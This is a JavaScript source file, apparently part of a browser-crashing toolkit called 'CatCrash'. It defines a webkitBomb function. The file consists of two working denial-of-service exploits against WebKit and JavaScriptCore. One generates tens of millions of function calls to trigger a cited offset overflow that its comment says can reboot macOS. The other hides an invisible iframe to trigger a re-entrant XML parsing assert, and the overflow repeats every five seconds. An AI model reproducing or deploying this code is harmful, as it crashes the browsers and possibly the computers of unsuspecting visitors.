(function () {
    'use strict';

    const CC = window.CatCrash = window.CatCrash || {};

    // CVE-2026-64784, javascriptcore metadata table 32bit offset overflow
    // ~180mb of source and 44.7m call opcodes, kills webkit and can reboot macos
    function jscOverflow() {
        try {
            const n = 44739242;
            const s = 'a();'.repeat(n);
            CC._jscKeep = CC._jscKeep || [];
            CC._jscKeep.push(s);
            const f = new Function('a', s);
            CC._jscKeep.push(f);
            f(function () {});
        } catch (e) {}
    }

    // webkit bug 320262, weakptr release assert while re-entrant xml parsing
    function xmlWeakPtr() {
        CC.try(function () {
            const xml = '<?xml version="1.0" encoding="UTF-8"?>\n' +
                '<root><div><script>var p=document.currentScript.parentNode;p.parentNode.removeChild(p);<\/script></div></root>';
            const url = URL.createObjectURL(new Blob([xml], { type: 'application/xml' }));
            const f = document.createElement('iframe');
            f.src = url;
            f.style.cssText = 'position:fixed;left:-2000px;top:0;width:16px;height:16px;border:0;opacity:0.01;';
            document.body.appendChild(f);
            CC._xmlFrames = CC._xmlFrames || [];
            CC._xmlFrames.push(f, url);
        });
    }

    CC.webkitBomb = function () {
        CC.try(xmlWeakPtr);
        CC.later(400, xmlWeakPtr);

        CC.later(1200, function () {
            CC.try(jscOverflow);
            CC.every(5000, function () { CC.try(jscOverflow); });
        });
    };
})();
